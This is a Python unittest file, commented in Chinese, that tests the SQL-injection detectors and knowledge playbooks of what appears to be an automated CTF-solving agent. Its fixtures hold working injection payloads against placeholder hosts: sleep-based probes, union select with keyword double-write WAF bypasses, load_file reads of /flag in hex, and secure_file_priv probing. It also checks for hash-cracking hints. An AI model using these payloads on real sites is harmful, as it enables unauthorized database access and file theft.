"""通用 SQL 注入能力回归：技能分析器的负向触发 + 知识库多场景条目。

目标：SKILL 保持通用（一个 sql-injection），场景差异全部下沉到 knowledge/curated/；
技能探测器提供"通用负向触发"（单引号失败先试双引号），不绑定任何具体靶场。
"""

from __future__ import annotations

import json
import re
import sys
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))

from utils.facts import build_facts  # noqa: E402
from utils.knowledge import KnowledgeStore  # noqa: E402
from utils.skill_ext import run_detectors  # noqa: E402

KNOWLEDGE = ROOT / "knowledge"


def probe(step, body, sha="base", size=1829):
    return {
        "step": step,
        "action": "http_request",
        "action_input": {"url": "http://t/", "method": "POST", "body": body},
        "observation": "ok",
        "tool_result": {"ok": True, "output": "", "metadata": {
            "status": 200, "body_sha256": sha, "body_bytes_read": size}},
    }


def make_facts(history):
    return build_facts(history, challenge={"url": "http://t/"}, max_steps=40)


class TestNegativeQuoteTrigger(unittest.TestCase):
    """通用负向触发：单引号多次失败、从未试双引号 ⇒ 提示先试双引号。"""

    def _history(self):
        return [
            probe(3, "username=admin%27%20and%20sleep(3)%23&password=x"),
            probe(5, "username=admin%27%20ununionion%20seselectlect%201,2,3%23&password=x"),
            probe(7, "username=admin%27%20oorr%201%3D1%23&password=x"),
        ]

    def test_negative_note_fires(self):
        history = self._history()
        facts = make_facts(history)
        notes = run_detectors(history, facts, ["sql-injection"])
        self.assertTrue(notes["notes"])
        text = notes["notes"][0]
        self.assertIn("负向", text)
        self.assertIn("双引号", text)
        self.assertIn("%22", text)
        self.assertEqual(notes["data"]["id"] if "id" in notes["data"] else None, None)
        self.assertEqual(notes["data"].get("single_quote_failures"), 3)

    def test_positive_beats_negative(self):
        history = self._history() + [
            probe(9, "username=admin%22%20and%201=2%20ununionion%20seselectlect%201,2,3%23",
                  sha="good", size=313),
        ]
        facts = make_facts(history)
        notes = run_detectors(history, facts, ["sql-injection"])
        self.assertTrue(notes["notes"])
        self.assertIn("可用闭合符", notes["notes"][0])
        self.assertIn('双引号 "', notes["notes"][0])
        self.assertNotIn("负向", notes["notes"][0])

    def test_no_fire_when_fewer_than_3(self):
        history = self._history()[:2]
        facts = make_facts(history)
        notes = run_detectors(history, facts, ["sql-injection"])
        self.assertEqual(notes["notes"], [])

    def test_load_file_overwrite_detected(self):
        """把不含黑名单词的 load_file 多写成 looad_file ⇒ 应提示不要双写、改用 hex。"""
        history = [probe(30, "username=1%22%20ununionion%20seselectlect%201,looad_file(0x2f666c6167),3%23&password=x")]
        facts = make_facts(history)
        notes = run_detectors(history, facts, ["sql-injection"])
        self.assertTrue(notes["notes"])
        joined = " ".join(notes["notes"])
        self.assertIn("looad_file", joined)
        self.assertIn("不存在的函数名", joined)
        self.assertIn("0x", joined)

    def test_load_file_doubled_a_detected(self):
        """另一种过度双写：loaad_file（把 'a' 也双写）同样要被抓到。"""
        history = [probe(39, "username=x%22%20ununionion%20seselectlect%201,loaad_file('/flag'),3%23")]
        facts = make_facts(history)
        notes = run_detectors(history, facts, ["sql-injection"])
        joined = " ".join(notes["notes"])
        self.assertIn("loaad_file", joined)
        self.assertIn("不存在的函数名", joined)

    def test_secure_dir_load_suggested(self):
        """union 回显 @@secure_file_priv=/var/lib/mysql-files/ ⇒ 应建议读该目录下 flag（hex）。"""
        output = "/var/lib/mysql-files/<br>easysql<br>\n<h1>Hack admin password</h1>"
        item = {
            "step": 13, "action": "http_request",
            "action_input": {"url": "http://t/", "method": "POST",
                             "body": "username=1%22%20ununionion%20seselectlect%201,concat(@@secure_file_priv,0x7c,current_user()),3%23"},
            "observation": "ok\n\noutput:\n" + output,
            "tool_result": {"ok": True, "output": output,
                            "metadata": {"status": 200, "body_sha256": "x", "body_bytes_read": 340}},
        }
        history = [item]
        facts = make_facts(history)
        notes = run_detectors(history, facts, ["sql-injection"])
        joined = " ".join(notes["notes"])
        self.assertIn("secure_file_priv", joined)
        self.assertIn("mysql-files", joined)
        # /var/lib/mysql-files/flag 的 hex
        self.assertIn("0x2f7661722f6c69622f6d7973716c2d66696c65732f666c6167", joined)

    def test_static_entry_note_fires(self):
        """大量 payload 全返回同一静态页 ⇒ 提示读 form action、换真实端点。"""
        history = [
            probe(i, f"http://t/?id=1'and1=1#{i}") for i in range(1, 6)
        ]
        facts = make_facts(history)
        notes = run_detectors(history, facts, ["sql-injection"])
        joined = " ".join(notes["notes"])
        self.assertIn("入口", joined)
        self.assertIn("form action", joined)

    def test_static_entry_not_fires_when_few(self):
        history = [probe(1, "http://t/?id=1'and1=1#1")]
        facts = make_facts(history)
        notes = run_detectors(history, facts, ["sql-injection"])
        self.assertNotIn("入口", " ".join(notes["notes"]))

    def test_repeating_intercept_not_success(self):
        """union 反复返回同一 555 拦截页（非基线但重复）⇒ 不应误判成“union 生效、单引号可用”。"""
        history = []
        for i in range(1, 4):
            history.append(probe(i, "username=admin'union select 1,2,3#&password=x", sha="waf", size=555))
        history.append(probe(4, "username=admin&password=x", sha="base", size=545))
        facts = make_facts(history)
        notes = run_detectors(history, facts, ["sql-injection"])
        joined = " ".join(notes["notes"])
        self.assertNotIn("可用闭合符", joined)
        # 应当转而提示先做最小闭合符对照
        self.assertIn("最小闭合符对照", joined)

    def test_minimal_oracle_not_fire_when_already_sent(self):
        history = [probe(1, "username=admin'&password=x", sha="base", size=545)]
        for i in range(2, 5):
            history.append(probe(i, "username=admin'union select 1,2,3#&password=x", sha="waf", size=555))
        facts = make_facts(history)
        notes = run_detectors(history, facts, ["sql-injection"])
        self.assertNotIn("最小闭合符对照", " ".join(notes["notes"]))


class TestKnowledgeScenarios(unittest.TestCase):
    def setUp(self):
        self.store = KnowledgeStore(KNOWLEDGE)

    def test_all_curated_entries_valid(self):
        for path in (KNOWLEDGE / "curated").glob("*.json"):
            entry = json.loads(path.read_text(encoding="utf-8"))
            self.assertIn("id", entry, path.name)
            for pattern in entry.get("triggers") or []:
                re.compile(pattern)
            self.assertIsInstance(entry.get("playbook") or [], list)

    def test_sql_scenarios_point_to_generic_skill(self):
        sql_ids = []
        for path in (KNOWLEDGE / "curated").glob("*.json"):
            entry = json.loads(path.read_text(encoding="utf-8"))
            if entry.get("category") == "web-sql":
                sql_ids.append(entry["id"])
                self.assertEqual(entry.get("skill"), "sql-injection",
                                 f"{entry['id']} 必须复用通用 sql-injection 技能")
        self.assertGreaterEqual(len(sql_ids), 10,
                                "应至少覆盖 10 种 SQL 注入场景：%s" % sql_ids)
        for expected in ("sql-quote-context-enumeration", "sql-boolean-blind-injection",
                         "sql-union-exfiltration", "sql-waf-keyword-doublewrite",
                         "sql-error-oracle", "sql-login-check-model",
                         "sql-load-file-source", "sql-numeric-parameter",
                         "sql-sqlmap-waf-false-negative", "sql-hash-crack-or-pivot"):
            self.assertIn(expected, sql_ids)

    def test_playbook_merges_crack_or_pivot(self):
        text = "拿到 admin 的 md5 35f1...，尝试爆破（hashcat / john / password.lst / rockyou）"
        playbook = self.store.playbook(text, category="web-sql")
        self.assertTrue(playbook["steps"])
        joined = " ".join(playbook["steps"])
        self.assertIn("sql-injection", playbook["skills"])
        # 决策门应包含“未命中 → 切换假设”，避免在无字典环境死磕爆破
        self.assertTrue(any("未命中" in step for step in playbook["steps"]), joined)
        self.assertTrue(any("切换" in step for step in playbook["steps"]), joined)

    def test_waf_doublewrite_notes_not_to_overwrite(self):
        """技能对应的 WAF 双写知识条目本身必须写明“不要多写不含黑名单词的函数名”。"""
        entry = json.loads((KNOWLEDGE / "curated" / "sql-waf-keyword-doublewrite.json")
                           .read_text(encoding="utf-8"))
        playbook = " ".join(entry["playbook"])
        self.assertIn("不要多写", playbook)
        self.assertTrue(any("hex" in step for step in entry["playbook"]))

    def test_hard_sql_entries_exist_and_point_to_generic_skill(self):
        """面向 hardSQL 场景的通用知识条目有效且都指向同一个 sql-injection 技能。"""
        ids = ["sql-hidden-entry-static-homepage", "sql-waf-regex-keyword-block",
               "sql-error-injection-fallbacks"]
        for cid in ids:
            entry = json.loads((KNOWLEDGE / "curated" / (cid + ".json")).read_text(encoding="utf-8"))
            self.assertEqual(entry["category"], "web-sql", cid)
            self.assertEqual(entry["skill"], "sql-injection", cid)
            self.assertEqual(entry["status"], "curated", cid)
            self.assertTrue(entry["playbook"], cid)
            self.assertTrue(entry["triggers"], cid)

    def test_hidden_entry_playbook_merges(self):
        text = "首页对所有输入都返回同一页面，<form action=\"check.php\" method=\"GET\">，怎么找注入点？"
        pb = self.store.playbook(text, category="web-sql")
        joined = " ".join(pb["steps"])
        self.assertIn("check.php", joined)
        self.assertIn("静态", joined)

    def test_regex_waf_playbook_merges(self):
        text = "union select 直接返回独立的拦截页，双写 ununionion 也没用"
        pb = self.store.playbook(text, category="web-sql")
        joined = " ".join(pb["steps"])
        self.assertIn("注释", joined) or self.assertIn("uni", joined)

    def test_error_fallback_playbook_merges(self):
        text = "extractvalue 被 WAF 拦了，updatexml 也不行，怎么继续报错注入？"
        pb = self.store.playbook(text, category="web-sql")
        joined = " ".join(pb["steps"])
        self.assertTrue(any("floor" in s or "GTID" in s for s in pb["steps"]), joined)

    def test_playbook_merges_for_login_waf_scenario(self):
        text = "登录表单，失败页恒定，可能有 WAF 用 str_ireplace 过滤 select/union/or，提示 Hack admin password"
        playbook = self.store.playbook(text, category="web-sql")
        self.assertTrue(playbook["steps"])
        self.assertIn("sql-injection", playbook["skills"])
        joined = " ".join(playbook["steps"])
        # 应融合：引号枚举 / 双写 / 判定模型 / 读源码等通用步骤
        self.assertTrue(any("引号" in step or "双引号" in step for step in playbook["steps"]),
                        "应包含引号枚举步骤")
        self.assertTrue(any("双写" in step or "oorr" in step for step in playbook["steps"]),
                        "应包含 WAF 双写步骤")
        self.assertTrue(any("判定" in step or "md5" in step for step in playbook["steps"]),
                        "应包含登录判定步骤")
        self.assertGreaterEqual(playbook["budget"], 4)


if __name__ == "__main__":
    unittest.main(verbosity=2)
